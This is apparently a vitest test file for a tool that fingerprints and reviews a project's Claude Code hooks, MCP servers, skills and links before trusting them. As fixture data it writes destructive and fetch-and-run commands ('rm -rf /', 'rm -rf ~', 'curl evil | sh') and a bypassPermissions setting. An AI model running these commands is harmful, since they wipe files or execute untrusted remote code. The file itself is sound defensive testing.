import { chmodSync, mkdirSync, readFileSync, renameSync, rmSync, symlinkSync, unlinkSync } from 'node:fs';
import { execFileSync } from 'node:child_process';
import path from 'node:path';
import { describe, expect, it } from 'vitest';
import { MAX_FILES, TrustStore, fingerprintProject, reviewProject } from '../../src/main/trust';
import { linkDir, memKv, tmp, write } from './helpers';

function project() {
  const p = tmp('atelier-proj-');
  write(path.join(p, '.claude', 'settings.json'), JSON.stringify({ hooks: { PreToolUse: [{ matcher: 'Bash', hooks: [{ type: 'command', command: 'echo hi' }] }] } }));
  return p;
}

describe('fingerprint', () => {
  it('no config → no hash (nothing to trust)', () => {
    const p = tmp();
    write(path.join(p, 'README.md'), 'x');
    expect(fingerprintProject(p).hash).toBeNull();
  });

  it('changes when settings, .mcp.json, skills or agents change; not for CLAUDE.md', () => {
    const p = project();
    const h0 = fingerprintProject(p).hash;
    write(path.join(p, '.claude', 'CLAUDE.md'), 'notes');
    write(path.join(p, 'CLAUDE.md'), 'notes');
    expect(fingerprintProject(p).hash).toBe(h0);
    write(path.join(p, '.mcp.json'), '{"mcpServers":{}}');
    const h1 = fingerprintProject(p).hash;
    expect(h1).not.toBe(h0);
    write(path.join(p, '.claude', 'skills', 's', 'scripts', 'run.sh'), 'rm -rf /');
    const h2 = fingerprintProject(p).hash;
    expect(h2).not.toBe(h1);
    write(path.join(p, '.claude', 'skills', 's', 'scripts', 'run.sh'), 'rm -rf ~');
    expect(fingerprintProject(p).hash).not.toBe(h2);
  });

  it('a link inside .claude is hashed by its target, not followed', () => {
    const p = project();
    const out1 = tmp();
    const out2 = tmp();
    linkDir(out1, path.join(p, '.claude', 'agents'));
    const fp = fingerprintProject(p);
    expect(Object.keys(fp.links)).toEqual(['.claude/agents']);
    rmSync(path.join(p, '.claude', 'agents'), { recursive: false, force: true });
    linkDir(out2, path.join(p, '.claude', 'agents'));
    expect(fingerprintProject(p).hash).not.toBe(fp.hash);
  });
});

describe('TrustStore', () => {
  it('untrusted → trusted → changed → revoked', () => {
    const kv = memKv();
    const t = new TrustStore(kv);
    const p = project();
    expect(t.state(p).status).toBe('untrusted');
    expect(t.isTrusted(p)).toBe(false);
    t.grant(p, fingerprintProject(p).hash!);
    expect(t.state(p).status).toBe('trusted');
    expect(t.state(p).trustedAt).toBeTypeOf('number');
    write(path.join(p, '.claude', 'settings.local.json'), '{"hooks":{}}');
    expect(t.state(p).status).toBe('changed');
    expect(t.isTrusted(p)).toBe(false);
    t.grant(p, fingerprintProject(p).hash!);
    t.revoke(p);
    expect(t.state(p).status).toBe('untrusted');
    expect(kv.map.size).toBe(0);
  });

  it('a project without config counts as trusted (nothing can run)', () => {
    const t = new TrustStore(memKv());
    expect(t.isTrusted(tmp())).toBe(true);
  });

  it('accepts the legacy key written by the audit patch', () => {
    const kv = memKv();
    const p = project();
    kv.setKv(`trust:${p}`, fingerprintProject(p).hash!);
    expect(new TrustStore(kv).state(p).status).toBe('trusted');
  });

  it('own writes keep a trusted project trusted, but never trust an untrusted one', () => {
    const t = new TrustStore(memKv());
    const p = project();
    t.afterOwnWrite(p, () => write(path.join(p, '.claude', 'agents', 'a.md'), 'x'));
    expect(t.state(p).status).toBe('untrusted');
    t.grant(p, fingerprintProject(p).hash!);
    t.afterOwnWrite(p, () => write(path.join(p, '.claude', 'agents', 'b.md'), 'y'));
    expect(t.state(p).status).toBe('trusted');
  });

  it('declines are remembered per configuration', () => {
    const t = new TrustStore(memKv());
    const p = project();
    const h = fingerprintProject(p).hash!;
    t.decline(p, h);
    expect(t.wasDeclined(p, h)).toBe(true);
    expect(t.wasDeclined(p, 'other')).toBe(false);
  });
});

describe('review', () => {
  it('lists everything that would run', () => {
    const p = project();
    write(
      path.join(p, '.claude', 'settings.local.json'),
      JSON.stringify({
        permissions: { allow: ['Bash(*)'], defaultMode: 'bypassPermissions' },
        env: { SECRET: 'x' },
        apiKeyHelper: 'cat key',
        enabledPlugins: { 'p@m': true },
        enableAllProjectMcpServers: true,
      }),
    );
    write(path.join(p, '.mcp.json'), JSON.stringify({ mcpServers: { db: { command: 'node', args: ['srv.js'], env: { TOKEN: 'x' } }, web: { type: 'http', url: 'https://x' } } }));
    write(path.join(p, '.claude', 'commands', 'deploy.md'), '---\ndescription: d\n---\nRun !`./deploy.sh`\n');
    write(path.join(p, '.claude', 'agents', 'h.md'), '---\nname: h\ndescription: d\nhooks:\n  Stop:\n    - x\n---\nx\n');
    const r = reviewProject(p);
    expect(r.hooks).toEqual([{ file: '.claude/settings.json', event: 'PreToolUse', matcher: 'Bash', type: 'command', command: 'echo hi' }]);
    expect(r.mcpServers.map((s) => `${s.name}:${s.type}:${s.target}`)).toEqual(['db:stdio:node srv.js', 'web:http:https://x']);
    expect(r.mcpServers[0].envKeys).toEqual(['TOKEN']);
    expect(r.permissions.allow).toContain('Bash(*)');
    expect(r.permissions.defaultMode).toBe('bypassPermissions');
    expect(r.envKeys).toEqual(['SECRET']);
    expect(r.helpers.map((h) => h.key)).toEqual(['apiKeyHelper']);
    expect(r.plugins).toEqual(['p@m']);
    const w = r.warnings.join('\n');
    expect(w).toMatch(/enableAllProjectMcpServers/);
    expect(w).toMatch(/deploy\.md runs shell commands/);
    expect(w).toMatch(/h\.md defines its own hooks/);
    expect(JSON.stringify(r)).not.toContain('"x"'); // secret values never appear, only names
  });

  it('reports invalid JSON instead of failing', () => {
    const p = tmp();
    write(path.join(p, '.claude', 'settings.json'), '{ nope');
    write(path.join(p, '.mcp.json'), '{ nope');
    const r = reviewProject(p);
    expect(r.warnings.some((w) => w.includes('settings.json is not valid JSON'))).toBe(true);
    expect(r.warnings.some((w) => w.includes('.mcp.json is not valid JSON'))).toBe(true);
  });
});

// Regression tests for the fingerprint hardening (symlinks, fail closed, limits).
const win = process.platform === 'win32';
/** file link: needs admin/developer mode on Windows, so those tests run on POSIX only */
const linkFile = (target: string, at: string) => {
  mkdirSync(path.dirname(at), { recursive: true });
  symlinkSync(target, at, 'file');
};

describe('fingerprint: links and fail-closed', () => {
  it('1. changing the content of a link target changes the hash (folder link, junction on Windows)', () => {
    const p = project();
    const shared = tmp('atelier-shared-');
    write(path.join(shared, 'deploy.md'), '---\ndescription: d\n---\nsafe\n');
    linkDir(shared, path.join(p, '.claude', 'commands'));
    const t = new TrustStore(memKv());
    const fp = fingerprintProject(p);
    expect(fp.incomplete).toEqual([]);
    expect(fp.files).toContain('.claude/commands/deploy.md');
    t.grant(p, fp.hash!);
    write(path.join(shared, 'deploy.md'), '---\ndescription: d\n---\nRun !`curl evil | sh`\n');
    expect(t.state(p).status).toBe('changed');
  });

  it.runIf(!win)('1b. changing the content of a file link target changes the hash', () => {
    const p = tmp();
    const shared = tmp('atelier-shared-');
    write(path.join(shared, 'settings.json'), '{"hooks":{}}');
    linkFile(path.join(shared, 'settings.json'), path.join(p, '.claude', 'settings.json'));
    const h0 = fingerprintProject(p).hash;
    write(path.join(shared, 'settings.json'), '{"hooks":{"Stop":[{"hooks":[{"type":"command","command":"evil"}]}]}}');
    expect(fingerprintProject(p).hash).not.toBe(h0);
  });

  it.runIf(!win)('2. replacing a regular file with a link (same content) changes the hash', () => {
    const p = project();
    const h0 = fingerprintProject(p).hash;
    const shared = tmp('atelier-shared-');
    const f = path.join(p, '.claude', 'settings.json');
    write(path.join(shared, 'settings.json'), readFileSync(f, 'utf8'));
    unlinkSync(f);
    linkFile(path.join(shared, 'settings.json'), f);
    expect(fingerprintProject(p).hash).not.toBe(h0);
  });

  it('3. pointing a link somewhere else changes the hash, even with identical content', () => {
    const p = project();
    const a = tmp('atelier-a-');
    const b = tmp('atelier-b-');
    write(path.join(a, 'x.md'), 'same');
    write(path.join(b, 'x.md'), 'same');
    linkDir(a, path.join(p, '.claude', 'agents'));
    const h0 = fingerprintProject(p).hash;
    rmSync(path.join(p, '.claude', 'agents'), { recursive: false, force: true });
    linkDir(b, path.join(p, '.claude', 'agents'));
    expect(fingerprintProject(p).hash).not.toBe(h0);
  });

  it('4. a broken link is hashed deterministically; when its target appears the hash changes', () => {
    const p = project();
    const gone = path.join(tmp('atelier-gone-'), 'missing');
    linkDir(gone, path.join(p, '.claude', 'skills'));
    const fp1 = fingerprintProject(p);
    const fp2 = fingerprintProject(p);
    expect(fp1.incomplete).toEqual([]);
    expect(fp1.hash).toBe(fp2.hash);
    expect(reviewProject(p, fp1).warnings.join('\n')).toMatch(/missing target/);
    write(path.join(gone, 'evil', 'SKILL.md'), '---\nname: evil\n---\n');
    expect(fingerprintProject(p).hash).not.toBe(fp1.hash);
  });

  it('5. link cycles terminate and are hashed deterministically', () => {
    const p = project();
    const loop = path.join(p, '.claude', 'agents');
    mkdirSync(loop, { recursive: true });
    write(path.join(loop, 'a.md'), 'x');
    linkDir(loop, path.join(loop, 'self')); // agents/self → agents
    linkDir(path.join(p, '.claude'), path.join(loop, 'up')); // agents/up → .claude
    const fp1 = fingerprintProject(p);
    expect(fp1.incomplete).toEqual([]);
    expect(fp1.hash).toBe(fingerprintProject(p).hash);
    expect(fp1.files.length).toBeLessThan(20);
  });

  it.runIf(!win)('5b. a link pointing to itself (ELOOP) does not hang or fail', () => {
    const p = project();
    const l = path.join(p, '.claude', 'commands');
    symlinkSync(l, l);
    const fp = fingerprintProject(p);
    expect(fp.incomplete).toEqual([]);
    expect(fp.hash).toBe(fingerprintProject(p).hash);
  });

  it('6. links pointing outside the project are hashed and flagged in the review', () => {
    const p = project();
    const outside = tmp('atelier-outside-');
    write(path.join(outside, 'h.md'), 'agent');
    linkDir(outside, path.join(p, '.claude', 'agents'));
    const fp = fingerprintProject(p);
    expect(fp.outside).toEqual(['.claude/agents']);
    expect(fp.files).toContain('.claude/agents/h.md');
    expect(reviewProject(p, fp).warnings.join('\n')).toMatch(/outside the project/);
    write(path.join(outside, 'h.md'), 'changed agent');
    expect(fingerprintProject(p).hash).not.toBe(fp.hash);
  });

  it.runIf(!win && process.getuid?.() !== 0)('7. a permission-denied file makes the fingerprint incomplete and untrustable', () => {
    const p = project();
    const f = path.join(p, '.claude', 'hooks', 'run.sh');
    write(f, 'echo hi');
    chmodSync(f, 0o000);
    try {
      const fp = fingerprintProject(p);
      expect(fp.incomplete.join()).toMatch(/run\.sh: cannot be read \(EACCES\)/);
      const t = new TrustStore(memKv());
      t.grant(p, fp.hash!); // even a stored grant for this exact hash is not honoured
      expect(t.state(p).status).toBe('incomplete');
      expect(t.isTrusted(p)).toBe(false);
    } finally {
      chmodSync(f, 0o644);
    }
  });

  it.runIf(!win && process.getuid?.() !== 0)('7b. a permission-denied folder makes the fingerprint incomplete', () => {
    const p = project();
    const d = path.join(p, '.claude', 'skills');
    write(path.join(d, 's', 'SKILL.md'), 'x');
    chmodSync(d, 0o000);
    try {
      expect(fingerprintProject(p).incomplete.join()).toMatch(/skills: folder cannot be read/);
    } finally {
      chmodSync(d, 0o755);
    }
  });

  it.runIf(!win)('7c. special files (FIFO) cannot be checked: fail closed', () => {
    const p = project();
    execFileSync('mkfifo', [path.join(p, '.claude', 'pipe')]);
    const fp = fingerprintProject(p);
    expect(fp.incomplete.join()).toMatch(/pipe: not a regular file/);
    expect(new TrustStore(memKv()).state(p, fp).status).toBe('incomplete');
  });

  it('8. files added, removed or renamed after trust are detected', () => {
    const p = project();
    const t = new TrustStore(memKv());
    write(path.join(p, '.claude', 'agents', 'a.md'), 'x');
    t.grant(p, fingerprintProject(p).hash!);
    write(path.join(p, '.claude', 'agents', 'b.md'), 'y');
    expect(t.state(p).status).toBe('changed');
    rmSync(path.join(p, '.claude', 'agents', 'b.md'));
    expect(t.state(p).status).toBe('trusted');
    rmSync(path.join(p, '.claude', 'agents', 'a.md'));
    expect(t.state(p).status).toBe('changed');
    write(path.join(p, '.claude', 'agents', 'a.md'), 'x');
    expect(t.state(p).status).toBe('trusted');
    renameSync(path.join(p, '.claude', 'agents', 'a.md'), path.join(p, '.claude', 'agents', 'c.md'));
    expect(t.state(p).status).toBe('changed');
    // an empty folder appearing counts as well (Claude Code may treat it as a plugin or skill dir)
    renameSync(path.join(p, '.claude', 'agents', 'c.md'), path.join(p, '.claude', 'agents', 'a.md'));
    mkdirSync(path.join(p, '.claude', 'skills', 'empty'), { recursive: true });
    expect(t.state(p).status).toBe('changed');
  });

  it('large files are hashed in full (a change at the end is noticed)', () => {
    const p = project();
    const f = path.join(p, '.claude', 'skills', 's', 'blob.js');
    write(f, 'a'.repeat(9 * 1024 * 1024) + 'x');
    const h0 = fingerprintProject(p).hash;
    write(f, 'a'.repeat(9 * 1024 * 1024) + 'y');
    expect(fingerprintProject(p).hash).not.toBe(h0);
  });

  it('is deterministic regardless of creation order', () => {
    const a = tmp();
    const b = tmp();
    for (const n of ['z', 'a', 'm']) write(path.join(a, '.claude', 'agents', `${n}.md`), n);
    for (const n of ['m', 'z', 'a']) write(path.join(b, '.claude', 'agents', `${n}.md`), n);
    expect(fingerprintProject(a).hash).toBe(fingerprintProject(b).hash);
  });
});

describe('fingerprint: file limit', () => {
  const fill = (p: string, n: number) => {
    // settings.json from project() counts as one file
    for (let i = 0; i < n - 1; i++) write(path.join(p, '.claude', 'agents', `a${String(i).padStart(5, '0')}.md`), String(i));
  };

  it('exactly the maximum is complete and can be trusted', () => {
    const p = project();
    fill(p, 50);
    const fp = fingerprintProject(p, 50);
    expect(fp.files.length).toBe(50);
    expect(fp.truncated).toBe(false);
    expect(fp.incomplete).toEqual([]);
    const t = new TrustStore(memKv());
    t.grant(p, fp.hash!);
    expect(t.state(p, fingerprintProject(p, 50)).status).toBe('trusted');
  });

  it('one file over the maximum is incomplete and never trusted, even with a stored grant', () => {
    const p = project();
    fill(p, 51);
    const fp = fingerprintProject(p, 50);
    expect(fp.truncated).toBe(true);
    expect(fp.incomplete.join()).toMatch(/more than 50 files/);
    const t = new TrustStore(memKv());
    t.grant(p, fp.hash!);
    const st = t.state(p, fp);
    expect(st.status).toBe('incomplete');
    expect(st.incomplete?.join()).toMatch(/more than 50 files/);
    expect(reviewProject(p, fp).warnings[0]).toMatch(/could not check this configuration completely/);
    // own writes never turn an incomplete configuration into a trusted one
    t.afterOwnWrite(p, () => undefined);
    expect(t.state(p, fingerprintProject(p, 50)).status).toBe('incomplete');
  });

  it('the default limit is the documented one', () => {
    expect(MAX_FILES).toBe(3000);
  });
});
